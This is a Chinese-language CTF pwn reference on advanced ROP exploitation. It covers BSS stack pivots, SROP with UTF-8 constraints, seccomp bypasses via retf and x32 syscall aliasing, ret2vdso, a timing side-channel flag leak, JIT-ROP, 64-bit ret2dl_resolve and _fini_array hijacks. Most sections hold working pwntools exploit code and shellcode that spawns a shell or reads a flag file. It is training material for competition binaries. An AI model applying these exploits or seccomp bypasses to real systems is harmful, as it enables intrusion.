# CTF Pwn - 高级 ROP 技术

## 目录
- [通过 leave;ret 双重栈迁移到 BSS（Midnightflag 2026）](#double-stack-pivot-to-bss-via-leaveret-midnightflag-2026)
- [受 UTF-8 Payload 约束的 SROP（DiceCTF 2026）](#srop-with-utf-8-payload-constraints-dicectf-2026)
- [Seccomp 绕过](#seccomp-bypass)
- [用 RETF 切换架构绕过 Seccomp（Midnightflag 2026）](#retf-architecture-switch-for-seccomp-bypass-midnightflag-2026)
- [输入反转场景下的栈上 Shellcode](#stack-shellcode-with-input-reversal)
- [.fini_array 劫持](#fini_array-hijack)
- [pwntools 模板](#pwntools-template)
  - [通过 Corefile 自动查找偏移（Crypto-Cat）](#automated-offset-finding-via-corefile-crypto-cat)
- [ret2vdso — 使用内核 vDSO Gadget（HTB Nowhere to go）](#ret2vdso--using-kernel-vdso-gadgets-htb-nowhere-to-go)
  - [步骤 1 — 栈泄露](#step-1--stack-leak)
  - [步骤 2 — 将 `/bin/sh` 写入已知地址](#step-2--write-binsh-to-known-address)
  - [步骤 3 — 通过 AT_SYSINFO_EHDR 查找 vDSO 基址](#step-3--find-vdso-base-via-at_sysinfo_ehdr)
  - [步骤 4 — Dump vDSO 并查找 gadget](#step-4--dump-vdso-and-find-gadgets)
  - [步骤 5 — execve ROP 链](#step-5--execve-rop-chain)
- [用 Vsyscall ROP 绕过 PIE（Hack.lu 2015）](#vsyscall-rop-for-pie-bypass-hacklu-2015)
- [利用 x32 ABI 系统调用号别名绕过 Seccomp（BCTF 2017）](#x32-abi-syscall-number-aliasing-for-seccomp-bypass-bctf-2017)
- [write() 被拦截时基于时间的盲 Shellcode（DEF CON 2017）](#time-based-blind-shellcode-when-write-blocked-def-con-2017)
- [JIT-ROP：在泄露的 libc 函数中扫描 syscall 字节（Codegate 2018）](#jit-rop-scan-for-syscall-byte-in-leaked-libc-function-codegate-2018)
- [ret2dl_resolve 64 位（Codegate 2018）](#ret2dl_resolve-64-bit-codegate-2018)
- [通过哥德巴赫分解构造仅含素数的 ROP（PlaidCTF 2018）](#prime-only-rop-via-goldbach-decomposition-plaidctf-2018)
- [利用不完美 Gadget 的栈迁移（RITSEC 2018）](#imperfect-gadget-stack-pivot-ritsec-2018)
- [_fini_array 双入口分阶段 ROP（Insomnihack 2019）](#_fini_array-double-entry-staged-rop-insomnihack-2019)
- [静态链接 libc 及内嵌 /bin/sh 字符串下的 ret2libc（TAMUctf 2019）](#ret2libc-via-statically-linked-libc--embedded-binsh-string-tamuctf-2019)
- [常用命令](#useful-commands)

关于核心 ROP 链构造、ret2csu、坏字符绕过、奇异 gadget 以及通过 xchg 进行栈迁移，参见 [rop-and-shellcode.md](rop-and-shellcode.md)。

---

## 通过 leave;ret 双重栈迁移到 BSS（Midnightflag 2026）

**模式（Eyeless）：** 小规模栈溢出（超出缓冲区 22 字节）——足以覆盖 RBP + RIP，但不足以放下 ROP 链。没有可用的 libc 泄露。使用两次 `leave; ret` 迁移将执行转移到 BSS，然后串联 `fgets` 调用写入任意长度的 ROP。

**阶段 1 — 迁移到 BSS：**
```python
BSS_STAGE = 0x404500  # writable BSS address
LEAVE_RET = 0x4013d9  # leave; ret gadget

# Overflow: 128-byte buffer + RBP + RIP
payload = b'A' * 128
payload += p64(BSS_STAGE)   # overwrite RBP → BSS
payload += p64(LEAVE_RET)   # leave sets RSP = RBP (BSS), then ret
```

**阶段 2 — 串联 fgets 以构造大 ROP：**
```python
# After pivot, RSP is at BSS_STAGE. Pre-place a mini-ROP there that
# calls fgets(BSS+0x600, 0x700, stdin) to read the real ROP chain:
POP_RDI = 0x4013a5
POP_RSI_R15 = 0x4013a3
SET_RDX_STDIN = 0x40136a  # gadget that sets rdx = stdin FILE*

stage2 = flat(
    SET_RDX_STDIN,
    POP_RDI, BSS_STAGE + 0x100,  # destination buffer
    POP_RSI_R15, 0x700, 0,       # size
    elf.plt['fgets'],             # fgets(buf, 0x700, stdin)
    BSS_STAGE + 0x100,            # return into the new ROP chain
)
```

**关键洞察：** `leave; ret` 等价于 `mov rsp, rbp; pop rbp; ret`。覆盖 RBP 就控制了 `leave` 之后 RSP 落在哪里。两次迁移解决了 "空间太小放不下 ROP" 的问题：第一次迁移移到 BSS，在那里一小段引导 ROP 调用 `fgets` 加载完整的 exploit。

**适用场景：** 溢出太小而放不下完整 ROP 链，并且二进制使用了可通过 PLT 调用的 `fgets`/`read`（或类似的输入函数）。BSS 总是可写且地址已知（无 PIE 或已泄露 PIE）。

---

## 受 UTF-8 Payload 约束的 SROP（DiceCTF 2026）

**模式（Message Store）：** 一个 Rust 二进制，其中越界的 color 索引从 GOT 读取到 memcpy，导致 `memcpy(stack, BUFFER, 0x1000)`——一次大规模的栈溢出。但 `from_utf8_lossy()` 会先验证缓冲区：任何非法 UTF-8 都会触发带有损坏替换数据的 `Cow::Owned`。**整个 0x1000 字节的 payload 必须是合法的 UTF-8。**

**为什么选择 SROP：** 普通 ROP gadget 地址包含大于 0x7f 的字节，这些字节不是合法的单字节 UTF-8。SROP 只需要 3 个 gadget（设置 rax=15、调用 syscall）即可触发 `sigreturn`，然后信号帧会为 `execve("/bin/sh", NULL, NULL)` 设置所有寄存器。

**UTF-8 多字节跨字段技巧：** 信号帧中的寄存器字段各占 8 字节并且紧密排列。一个 3 字节的 UTF-8 序列可以从一个字段开始、在下一个字段结束：

```python
from pwn import *

# r15 is the field immediately before rdi in the sigframe
# rdi = pointer to "/bin/sh" = 0x2f9fb0 → bytes [B0, 9F, 2F, ...]
# B0, 9F are UTF-8 continuation bytes (10xxxxxx) — invalid as sequence start
# Solution: set r15's last byte to 0xE0 (3-byte UTF-8 leader)
# E0 B0 9F = valid UTF-8 (U+0C1F) spanning r15→rdi boundary

frame = SigreturnFrame()
frame.rax = 59          # execve
frame.rdi = buf_addr + 0x178  # address of "/bin/sh\0"
frame.rsi = 0
frame.rdx = 0
frame.rip = syscall_addr
frame.r15 = 0xE000000000000000  # Last byte 0xE0 starts 3-byte UTF-8 seq

# ROP preamble: 3 UTF-8-safe gadgets
payload = b'\x00' * 0x48           # padding to return address
payload += p64(pop_rax_ret)        # set rax = 15 (sigreturn)
payload += p64(15)
payload += p64(syscall_ret)        # trigger sigreturn
payload += bytes(frame)
# Place "/bin/sh\0" at offset 0x178 in BUFFER
```

**适用场景：** 任何 payload 字节要经过 UTF-8 验证的 exploit（Rust `String`、`from_utf8`、JSON 解析器）。SROP 能最小化必须保持 UTF-8 安全的 gadget 地址数量。

**关键洞察：** 多字节 UTF-8 序列（2-4 字节）可以跨越结构化数据（信号帧、ROP 链）中相邻的字段。将引导字节（0xC0-0xF7）设置为某个字段的最后一个字节，使下一字段中的延续字节（0x80-0xBF）与之组成合法序列。

## Seccomp 绕过

当 seccomp 拦截 `open()`/`read()` 时可用的替代系统调用：
- `openat()`（257）、`openat2()`（437，常被遗漏！）、`sendfile()`（40）、`readv()`/`writev()`

**检查规则：** `seccomp-tools dump ./binary`

关于条件性缓冲区地址限制、无重定位的 shellcode 构造（call/pop 技巧）、从反汇编分析 seccomp、`scmp_arg_cmp` 结构体布局，参见 [advanced.md](advanced.md)。

## 用 RETF 切换架构绕过 Seccomp（Midnightflag 2026）

**模式（Eyeless）：** Seccomp 在 64 位模式下拦截 `execve`、`execveat`、`open`、`openat`。切换到 32 位（IA-32e 兼容模式），在那里系统调用号不同，过滤器不适用。

**工作原理：** `retf`（远返回）指令从栈中弹出 RIP 再弹出 CS。设置 `CS = 0x23` 会将 CPU 切换到 32 位兼容模式。在 32 位模式下，`int 0x80` 使用的系统调用号不同：`open=5`、`read=3`、`write=4`、`exit=1`。

**切换模式的 ROP 链：**
```python
POP_RDX_RBX = libc_base + 0x8f0c5  # pop rdx; pop rbx; ret
POP_RDI     = 0x4013a5
POP_RSI_R15 = 0x4013a3
RETF        = libc_base + 0x294bf   # retf gadget in libc

# Step 1: mprotect BSS as RWX for shellcode
rop  = flat(POP_RDI, 0x404000)          # addr = BSS page
rop += flat(POP_RSI_R15, 0x1000, 0)     # size = page
rop += flat(POP_RDX_RBX, 7, 0)          # prot = RWX
rop += flat(libc_base + libc.sym.mprotect)

# Step 2: Far return to 32-bit shellcode on BSS
rop += flat(RETF)
rop += p32(0x404a80)   # 32-bit EIP (shellcode address on BSS)
rop += p32(0x23)        # CS = 0x23 (IA-32e compatibility mode)
```

**32 位 shellcode（open/read/write flag）：**
```nasm
mov esp, 0x404100       ; set up 32-bit stack
push 0x67616c66         ; "flag" (reversed)
push 0x2f2f2f2f         ; "////"
mov ebx, esp            ; ebx = filename pointer

mov eax, 5              ; SYS_open (32-bit)
xor ecx, ecx            ; O_RDONLY
int 0x80                ; open("////flag", O_RDONLY)

mov ebx, eax            ; fd from open
mov ecx, esp            ; buffer
mov edx, 0x100          ; size
mov eax, 3              ; SYS_read (32-bit)
int 0x80

mov edx, eax            ; bytes read
mov ecx, esp            ; buffer
mov ebx, 1              ; stdout
mov eax, 4              ; SYS_write (32-bit)
int 0x80

mov eax, 1              ; SYS_exit
int 0x80
```

**关键洞察：** 为 `AUDIT_ARCH_X86_64` 配置的 seccomp 过滤器不会检查 32 位的 `int 0x80` 系统调用。在 libc 中找到的 `retf` gadget 通过加载 CS=0x23 来切换架构。由于 32 位 shellcode 必须从可写且可执行的内存运行，因此需要先用 `mprotect` 将某个内存区域设为可执行。

**在 libc 中查找 retf：**
```bash
ROPgadget --binary libc.so.6 | grep retf
# Or search for byte 0xcb:
objdump -d libc.so.6 | grep -w retf
```

**适用场景：** Seccomp 拦截了关键的 64 位系统调用（`open`、`openat`、`execve`），但没有使用 `SECCOMP_FILTER_FLAG_SPEC_ALLOW`，也没有检查 `AUDIT_ARCH`。可结合 `mprotect` 将 BSS/堆设为可执行，以容纳 32 位 shellcode。

---

## 输入反转场景下的栈上 Shellcode

**模式（Scarecode）：** 二进制在返回前会反转输入缓冲区。

**策略：**
1. 通过信息泄露命令泄露地址（绕过 PIE）
2. 找到 `sub rsp, 0x10; jmp *%rsp` gadget
3. 预先反转 shellcode 和 RIP 覆盖字节
4. 使用 6 字节部分 RIP 覆盖（避免规范地址中的 null 字节）
5. 放置 trampoline（`jmp short`）跳回 NOP sled + shellcode

**使用 `scanf("%s")` 时避免 null 字节：**
- 无法在 payload 中嵌入 `\x00`
- 使用部分指针覆盖（6 字节）——由于处于同一映射，高 2 字节相同
- 使用短跳转和 NOP sled，而不是多地址的 ROP 链

## .fini_array 劫持

**适用场景：** 可写的 `.fini_array` + 任意写原语。当 `main()` 返回时，其中的条目会被作为函数指针调用。即使 Full RELRO 也有效。

```python
# Find .fini_array address
fini_array = elf.get_section_by_name('.fini_array').header.sh_addr
# Or: objdump -h binary | grep fini_array

# Overwrite with format string %hn (2-byte writes)
writes = {
    fini_array: target_addr & 0xFFFF,
    fini_array + 2: (target_addr >> 16) & 0xFFFF,
}
```

**相比 GOT 覆盖的优势：** 即使 Full RELRO 也有效（`.fini_array` 位于不同段中）。与用于 shellcode 的 RWX 区域结合时尤为有用。

## pwntools 模板

```python
from pwn import *

elf = ELF('./binary', checksec=False)
context.binary = elf
context.log_level = 'debug'

HOST = args.HOST or 'host'
PORT = args.PORT or 1337

def conn():
    if args.GDB:
        return gdb.debug(elf.path, gdbscript='init-pwndbg\ncontinue')
    elif args.REMOTE:
        return remote(HOST, PORT)
    return process(elf.path)

io = conn()
# exploit here
io.interactive()
```

### 通过 Corefile 自动查找偏移（Crypto-Cat）

无需手动执行 `cyclic -l`，自动确定缓冲区溢出偏移：
```python
def find_offset(exe):
    p = process(exe, level='warn')
    p.sendlineafter(b'>', cyclic(500))
    p.wait()
    # x64: read saved RIP from stack pointer
    offset = cyclic_find(p.corefile.read(p.corefile.sp, 8))
    # x86: use pc directly
    # offset = cyclic_find(p.corefile.pc)
    log.warn(f'Offset: {offset}')
    return offset
```

**关键洞察：** pwntools 会从崩溃的进程中自动生成 core 文件。从 `corefile.sp`（x64）或 `corefile.pc`（x86）读取保存的返回地址并传给 `cyclic_find()`，即可得到精确偏移。省去了手工 GDB 检查。

## ret2vdso — 使用内核 vDSO Gadget（HTB Nowhere to go）

**模式：** 静态链接的二进制，函数极少，且没有任何有用的 ROP gadget（没有 `pop rdi`、`pop rsi`、`pop rax` 等）。Linux 内核会向每个进程映射一个 vDSO（Virtual Dynamic Shared Object），其中包含足够用于 `execve` 的 gadget。

### 步骤 1 — 栈泄露

溢出缓冲区并读回比发送更多的字节，以泄露栈指针：
```python
p.send(b'A' * 0x20)
resp = p.recv(0x80)
leak = u64(resp[0x30:0x38])
stackbase = (leak & 0x0000FFFFFFFFF000) - 0x20000
```

### 步骤 2 — 将 `/bin/sh` 写入已知地址

通过 ROP 使用二进制自身的 `read` 函数，将 `/bin/sh\0` 放到页对齐的栈地址：
```python
payload = b'B' * 32 + p64(READ_FUNC) + p64(LOOP) + p64(0x8) + p64(stackbase)
p.sendline(payload)
p.send(b'/bin/sh\x00')
```

### 步骤 3 — 通过 AT_SYSINFO_EHDR 查找 vDSO 基址

使用二进制自身的 `write` 函数 dump 栈。查找保存 vDSO 基址的 `AT_SYSINFO_EHDR`（auxv 类型 `0x21`）：
```python
# Dump 0x21000 bytes from stackbase
for i in range(0, len(stackdump) - 15, 8):
    val = u64(stackdump[i:i+8])
    if val == 0x21:  # AT_SYSINFO_EHDR
        next_val = u64(stackdump[i+8:i+16])
        if 0x7f0000000000 <= next_val <= 0x7fffffffffff and (next_val & 0xFFF) == 0:
            vdso_base = next_val
            break
```

### 步骤 4 — Dump vDSO 并查找 gadget

从 `vdso_base` dump 0x2000 字节（使用二进制自身的 `write` 函数），然后搜索 gadget。常见的 vDSO gadget：
```python
POP_RDX_RAX_RET     = vdso_base + 0xba0  # pop rdx; pop rax; ret
POP_RBX_R12_RBP_RET = vdso_base + 0x8c6  # pop rbx; pop r12; pop rbp; ret
MOV_RDI_RBX_SYSCALL = vdso_base + 0x8e3  # mov rdi, rbx; mov rsi, r12; syscall
```

### 步骤 5 — execve ROP 链

```python
payload = b'A' * 32
payload += p64(POP_RDX_RAX_RET)
payload += p64(0x0)              # rdx = NULL (envp)
payload += p64(59)               # rax = execve
payload += p64(POP_RBX_R12_RBP_RET)
payload += p64(stackbase)        # rbx → rdi = &"/bin/sh"
payload += p64(0x0)              # r12 → rsi = NULL (argv)
payload += p64(0xdeadbeef)       # rbp (dummy)
payload += p64(MOV_RDI_RBX_SYSCALL)
```

**关键洞察：** vDSO 与内核相关——不同的内核有不同的 gadget 偏移。始终应 dump 远程的 vDSO，而不是假设与本地偏移相同。栈上的 auxv `AT_SYSINFO_EHDR`（类型 0x21）是查找 vDSO 基址的可靠方式。

**识别方法：** 静态链接、函数很少、没有 libc、没有有用 gadget 的二进制。QEMU 托管的挑战通常运行带有独特 vDSO 布局的自定义内核。

---

## 用 Vsyscall ROP 绕过 PIE（Hack.lu 2015）

在较老的 Linux 内核上，vsyscall 页映射在固定地址（`0xffffffffff600000-0xffffffffff601000`），与 ASLR/PIE 无关。每个 vsyscall 入口都以 `ret` 结尾，从而在已知地址提供 gadget：

- `0xffffffffff600000` — gettimeofday（ret 位于 +0x9）
- `0xffffffffff600400` — time（ret 位于 +0x9）
- `0xffffffffff600800` — getcpu（ret 位于 +0x9）

使用 vsyscall 的 `ret` gadget 将栈滑动到执行部分返回地址覆盖的位置：

```python
from pwn import *

payload = b'A' * 72                      # padding to return address
payload += p64(0xffffffffff600400)        # vsyscall time: acts as NOP-ret
payload += p64(0xffffffffff600400)        # second NOP-ret for alignment
payload += b"\x8b\x10"                    # partial overwrite to target (2 bytes)
```

**关键洞察：** 即使有 PIE+ASLR，Vsyscall 地址也是固定的。现代内核会模拟 vsyscall（陷入内核），但地址仍然可预测。可用 `cat /proc/self/maps | grep vsyscall` 检查。

**注意：** 一些较新的内核完全禁用了 vsyscall（`vsyscall=none`）。依赖此技术前请先确认其可用性。

---

## 利用 x32 ABI 系统调用号别名绕过 Seccomp（BCTF 2017）

**模式：** Linux x32 ABI（64 位内核上的 32 位指针）使用第 30 位置位（`0x40000000`）的系统调用号。大多数 seccomp BPF 过滤器只用已知系统调用号检查低 32 位，从而漏掉 x32 变体。

```c
// Standard execve blocked by seccomp: syscall 59
// x32 ABI variant: syscall 0x40000000 | 59 = 0x4000003B
// Often passes through BPF filters that check for exact match on 59
syscall(0x4000003B, "/bin/sh", NULL, NULL);
```

```python
from pwn import *

# ROP chain using x32 ABI syscall number to bypass seccomp
pop_rax = libc_base + rax_gadget
pop_rdi = libc_base + rdi_gadget
pop_rsi = libc_base + rsi_gadget
pop_rdx = libc_base + rdx_gadget
syscall_ret = libc_base + syscall_gadget

rop = flat(
    pop_rax, 0x4000003B,              # x32 execve (bypasses seccomp)
    pop_rdi, binsh_addr,              # "/bin/sh"
    pop_rsi, 0,                       # argv = NULL
    pop_rdx, 0,                       # envp = NULL
    syscall_ret,                      # trigger x32 execve
)
```

**关键洞察：** x32 ABI 会将 `0x40000000` 按位或进系统调用号。检查 `SCMP_ACT_KILL` 是否作用于 `__NR_execve`（59）的 seccomp 过滤器会漏掉 `__NR_execve | __X32_SYSCALL_BIT`（0x4000003B），而内核仍会将其分发到同一个处理函数。这在以 `CONFIG_X86_X32=y` 编译的内核上有效（在较老的发行版中很常见）。

**识别时机：** Seccomp 过滤器通过精确匹配或范围检查拦截特定系统调用号。用 `seccomp-tools dump ./binary` dump BPF，检查它在比较前是否验证 `AUDIT_ARCH` 或屏蔽 x32 位。如果两者都没有，x32 别名绕过即可通过过滤器。

**缓解措施检查：** 现代 seccomp 策略使用 `SECCOMP_RET_KILL_PROCESS` 并显式验证 `AUDIT_ARCH_X86_64`，从而阻断此技术。

**参考：** BCTF 2017

---

## write() 被拦截时基于时间的盲 Shellcode（DEF CON 2017）

**模式：** 当 seccomp 拦截了所有输出类系统调用（`write`、`sendto`、`writev`）时，利用计时侧信道逐字符外带 flag 数据：将每个字节与猜测值比较，匹配时循环。

```nasm
; Read flag into buffer, then compare character N
; Assumes flag has been read into rsi via allowed read() syscall
mov al, [rsi + N]      ; flag byte N
cmp al, 0x41           ; compare with guess 'A'
jne done               ; skip if no match
; Timing loop: burns ~4 seconds on match
xor ecx, ecx
.loop: inc ecx
cmp ecx, 0xffffffff
jne .loop
done: xor edi, edi
mov eax, 60            ; exit
syscall
```

```python
from pwn import *
import time

FLAG_LEN = 40
CHARSET = string.printable

def guess_byte(offset, guess_char):
    """Send shellcode that delays if flag[offset] == guess_char"""
    sc = shellcraft.amd64.linux.open("flag.txt", 0)
    sc += shellcraft.amd64.linux.read("rax", "rsp", 100)
    sc += f"""
        mov al, byte ptr [rsp + {offset}]
        cmp al, {ord(guess_char)}
        jne done
        xor ecx, ecx
    loop:
        inc ecx
        cmp ecx, 0xffffffff
        jne loop
    done:
        xor edi, edi
        mov eax, 60
        syscall
    """
    r = remote(host, port)
    r.send(asm(sc))
    start = time.time()
    try:
        r.recvall(timeout=6)
    except:
        pass
    elapsed = time.time() - start
    r.close()
    return elapsed > 3.0  # Match if response took > 3 seconds

flag = ""
for i in range(FLAG_LEN):
    for c in CHARSET:
        if guess_byte(i, c):
            flag += c
            print(f"Flag so far: {flag}")
            break
```

**关键洞察：** 当 seccomp 拦截所有输出类系统调用（`write`、`sendto`、`writev`）时，仍可通过将 flag 字节与猜测值比较并在匹配时消耗 CPU 时间来外带。响应时间差（瞬间 vs 约 4 秒）揭示了猜测是否正确。最坏情况最多需要 256 * flag_length 次连接，但可打印 ASCII 可将其减少到约 95 * flag_length。

**识别时机：** Seccomp 允许 `open`/`read`，但拦截所有 write 族系统调用。同样适用于二进制完全没有输出路径的情况（例如嵌入式系统、裸机挑战）。

**参考：** DEF CON 2017

---

## JIT-ROP：在泄露的 libc 函数中扫描 syscall 字节（Codegate 2018）

**模式：** 不通过识别远程 libc 版本来寻找 gadget，而是泄露一个 GOT 条目（例如 `read@GOT`），再读取该函数的机器码以在其中找到 `syscall` 指令。利用 `read()` 的返回值来控制 `rax` 中的系统调用号。

**利用过程：**
```python
from pwn import *

# Step 1: Leak read@GOT address via format string / arbitrary read
read_addr = leak_got(elf.got['read'])
log.info(f"read() @ {hex(read_addr)}")

# Step 2: Read bytes within read() function body
# Use an arbitrary read primitive (e.g., format string %s, or read() itself)
read_bytes = read_memory(read_addr, 0x100)

# Step 3: Find syscall opcode (0x0f 0x05) within read()
syscall_offset = read_bytes.index(b'\x0f\x05')
syscall_addr = read_addr + syscall_offset
log.info(f"syscall @ {hex(syscall_addr)}")

# Step 4: Overwrite an unused GOT entry (e.g., srand) with syscall address
write_got(elf.got['srand'], syscall_addr)

# Step 5: Build ROP chain for execve via syscall
# Trick: read() return value sets rax, so read exactly 59 bytes for __NR_execve
pop_rdi = rop_gadget  # pop rdi; ret
pop_rsi = rop_gadget  # pop rsi; ret
pop_rdx = rop_gadget  # pop rdx; ret

payload = flat(
    pop_rdi, 0,                    # fd = stdin
    pop_rsi, bss_addr,             # buf = writable BSS
    pop_rdx, 59,                   # count = 59 = __NR_execve
    elf.plt['read'],               # read(0, bss, 59) → rax = 59
    pop_rdi, binsh_addr,           # rdi = "/bin/sh"
    pop_rsi, 0,                    # rsi = NULL
    pop_rdx, 0,                    # rdx = NULL
    elf.plt['srand'],              # calls syscall (GOT overwritten)
    # rax=59, rdi="/bin/sh", rsi=0, rdx=0 → execve("/bin/sh", NULL, NULL)
)
io.sendline(payload)

# Send exactly 59 bytes so read() returns 59 (sets rax = __NR_execve)
io.send(b'A' * 59)
```

**为什么 read() 总是包含 syscall：**
```text
read() in libc is a thin wrapper around the syscall instruction:
  mov eax, 0        ; SYS_read
  syscall            ; <-- this is what we're scanning for
  cmp rax, -4096
  ...
The bytes 0x0f 0x05 (syscall) are guaranteed to exist within read()
```

**关键洞察：** 每个 libc 函数的代码段都包含有用的 gadget。`read()` 内部总是包含一条 `syscall` 指令。通过泄露 GOT 条目并读取该函数的机器码，就无需知道 libc 版本即可找到 `syscall`。`read()` 系统调用的返回值恰好会把 `rax` 设为读取的字节数——恰好发送 59 字节（`__NR_execve`）即可设置系统调用号。这样就无需 `pop rax; ret` gadget。

**识别时机：** Partial RELRO（GOT 可写）、无法获得 libc 版本，但可以泄露 GOT 条目并读取任意内存。任何内部执行系统调用的函数（`read`、`write`、`open`、`mmap`）都包含 `0f 05` 字节。优先选择 `read()`，因为其返回值能自然地控制 `rax`。

**参考：** Codegate 2018

---

## ret2dl_resolve 64 位（Codegate 2018）

**模式：** 在可写内存（BSS）中伪造 `Elf64_Rela`、`Elf64_Sym` 和 dynstr 条目，诱使动态链接器解析任意 libc 函数（例如 `system`），而无需知道 libc 基址。64 位变体需要将 link_map 中的版本表指针置 NULL 以绕过 VERSYM 检查。

**动态解析的工作原理：**
```text
PLT stub → _dl_runtime_resolve(link_map, reloc_index)
  1. Look up Elf64_Rela at .rela.plt[reloc_index]
  2. Extract symbol index from r_info
  3. Look up Elf64_Sym at .dynsym[sym_index]
  4. Read symbol name from .dynstr + st_name offset
  5. Search loaded libraries for that symbol name
  6. [64-bit only] Check version via .gnu.version[sym_index]  ← must bypass
  7. Write resolved address to GOT, jump to it
```

**伪造结构体：**
```python
from pwn import *

# Target: resolve system() by forging resolution structures in BSS
BSS = 0x601000          # writable memory
STRTAB = elf.dynamic_value_by_tag('DT_STRTAB')
SYMTAB = elf.dynamic_value_by_tag('DT_SYMTAB')
JMPREL = elf.dynamic_value_by_tag('DT_JMPREL')

# Calculate offsets so forged structures are self-consistent
fake_rela_addr = BSS + 0x100
fake_sym_addr = BSS + 0x200
fake_str_addr = BSS + 0x300

# Forged Elf64_Sym (24 bytes)
# st_name: offset into dynstr where "system\x00" lives
# st_info: STT_FUNC | STB_GLOBAL
# st_other, st_shndx: 0
# st_value, st_size: 0 (unresolved)
sym_index = (fake_sym_addr - SYMTAB) // 24  # index into symtab
fake_sym = flat(
    p32(fake_str_addr - STRTAB),  # st_name (offset to "system" in dynstr)
    p8(0x12),                      # st_info = STT_FUNC | STB_GLOBAL<<4
    p8(0),                         # st_other
    p16(0),                        # st_shndx = SHN_UNDEF
    p64(0),                        # st_value
    p64(0),                        # st_size
)

# Forged Elf64_Rela (24 bytes)
# r_offset: GOT slot to write resolved address
# r_info: (sym_index << 32) | R_X86_64_JUMP_SLOT
# r_addend: 0
reloc_index = (fake_rela_addr - JMPREL) // 24
fake_rela = flat(
    p64(BSS + 0x400),                      # r_offset (writable GOT slot)
    p64((sym_index << 32) | 7),            # r_info: sym_idx | R_X86_64_JUMP_SLOT
    p64(0),                                 # r_addend
)

# Forged dynstr entry
fake_str = b"system\x00"

# Write all structures to BSS via ROP chain
# ...

# CRITICAL: Bypass VERSYM check for 64-bit
# Overwrite link_map->l_info[DT_VERSYM] with NULL
# This skips version validation entirely
# link_map address can be read from GOT[1]
link_map_addr = read_got(1)  # GOT[1] = link_map pointer
# l_info[DT_VERSYM] is at link_map + 0x1c8 (glibc-dependent)
versym_ptr = link_map_addr + 0x1c8
write_memory(versym_ptr, p64(0))  # NULL → skip version check

# Trigger resolution: call PLT stub with forged reloc_index
# _dl_runtime_resolve follows our forged chain:
#   fake Rela → fake Sym → fake dynstr "system"
#   → resolves system() → writes to fake GOT slot → jumps to system()
```

**用于触发的 ROP 链：**
```python
# After writing fake structures to BSS:
# Push reloc_index and jump to PLT[0] (the universal resolver stub)
plt_stub = elf.get_section_by_name('.plt').header.sh_addr

payload = flat(
    pop_rdi, binsh_addr,           # rdi = "/bin/sh" for system()
    plt_stub,                       # push link_map; jmp _dl_runtime_resolve
    p64(reloc_index),              # relocation index into forged .rela.plt
)
```

**关键洞察：** 由于 VERSYM 检查，64 位 ret2dl_resolve 比 32 位更难。将 `link_map->l_info[DT_VERSYM]` 覆盖为 NULL 即可完全跳过版本验证。之后标准方法即可奏效：在可写内存中伪造 Rela -> Sym -> dynstr 链，用精心构造的 reloc index 通过 PLT stub 触发解析。这样无需知道 libc 基址即可解析任意 libc 函数——动态链接器会替你完成工作。

**识别时机：** 没有可用的 libc 泄露、Partial RELRO（PLT/GOT 可写）、二进制有足够的 ROP gadget 可写入 BSS 并控制函数参数。适用于任何 glibc 版本（通过 NULL 绕过 VERSYM 是通用的）。当远程 libc 版本完全未知时，优先使用此方法而不是盲目识别 libc。

**参考：** Codegate 2018

---

## 通过哥德巴赫分解构造仅含素数的 ROP（PlaidCTF 2018）

**模式：** 挑战要求攻击者写入的每个栈字都必须是素数（每个槽位上的 `miller_rabin(val)` 都必须返回 true）。直接的 gadget 地址几乎永远不是素数，因此 ROP 链看起来无法构造。

**利用方式：** 哥德巴赫猜想保证每个大于 2 的偶数都是两个素数之和。将每个目标 gadget 地址 `g` 表示为 `g = p1 + p2`，其中 `p1, p2` 均为素数，并将它们写入相邻的栈槽。一个小的 "素数加法器" gadget（`pop rax; pop rdx; add rax, rdx; push rax; ret`，或对栈的读-改-写）会在消费它的 `ret` 之前把两半合并成真正的 gadget 指针。

```python
from sympy import isprime, nextprime

def prime_split(addr):
    # Returns (p1, p2) with p1 + p2 == addr and both prime
    if addr % 2:  # odd: (2, addr-2) if addr-2 prime, else search
        if isprime(addr - 2): return (2, addr - 2)
    p1 = 3
    while not (isprime(p1) and isprime(addr - p1)):
        p1 = nextprime(p1)
    return (p1, addr - p1)
```

串联多个 `(p1, p2, adder)` 三元组来合成任意 gadget 地址，同时每个原始栈字仍能通过素性过滤。

**关键洞察：** 对栈内容的数论约束总可以通过把值写成若干可接受部分的和/异或/积，并添加一个在运行时重新组合它们的微型归约 gadget 来破解。哥德巴赫为地址提供了构造性的两项分解；拉格朗日四平方定理对要求完全平方数的约束也类似适用。

**参考：** PlaidCTF 2018 — writeup 10017

---

## 利用不完美 Gadget 的栈迁移（RITSEC 2018）

**模式：** 经典的栈迁移使用 `leave; ret` 或 `xchg esp, eax; ret`，但有时唯一可用的 gadget 带有无害的中间指令。像 `pop ebp; add al, 0x89; pop esp; and al, 0x30; add esp, 0x24; ret` 这样的 gadget 仍然可以迁移 `esp`——`add al`/`and al` 的副作用不会破坏 `esp`，而末尾的 `add esp, 0x24` 只是跳过你用垃圾数据预先填充的 9 个槽位。

```asm
0x80c0620: pop ebp ; add al, 0x89 ; pop esp ; and al, 0x30 ; add esp, 0x24 ; ret
```

在正确的槽位放置受控的堆地址，使 `pop esp` 将你落到伪造的栈上，然后在真正的链之前预留 9 个 dummy dword 来吸收 `add esp, 0x24`。

**关键洞察：** 不要因为 gadget 有噪音就拒绝它们。逐行推演每个 gadget；只要没有指令破坏 `esp`，即使存在多余算术运算，该 gadget 仍能完成迁移。

**参考：** RITSEC CTF 2018 — Yet Another HR Management Framework，writeup 12287

---

## _fini_array 双入口分阶段 ROP（Insomnihack 2019）

**模式：** 静态链接的二进制没有可劫持的 PLT/GOT。不过，`_fini_array` 存储了在 `exit()` 时被调用的指针。覆盖两个条目，使第一次调用执行 `do_overwrite`（一个允许你分阶段写入更多字节的 gadget），第二次再次执行它，从而能在连续的 exit 之间逐段追加 ROP。

```text
_fini_array[0] = do_overwrite   # stage 1: write next segment
_fini_array[1] = do_overwrite   # stage 2: write final segment + trigger
```

使用 `add rsp, N; ret` 迁移向下走过当前的 `rsp`，使每个阶段都拼接到前一个 ROP 帧上。

**关键洞察：** 在静态二进制中，`_fini_array` 实际上就是一张可重入的回调表。两个条目加上任意 "向 addr 写入 N 字节" 的原语，就能在不重启进程的情况下获得无限的 ROP 深度。

**参考：** Insomnihack teaser 2019 — onewrite，writeup 12912

---

## 静态链接 libc 及内嵌 /bin/sh 字符串下的 ret2libc（TAMUctf 2019）

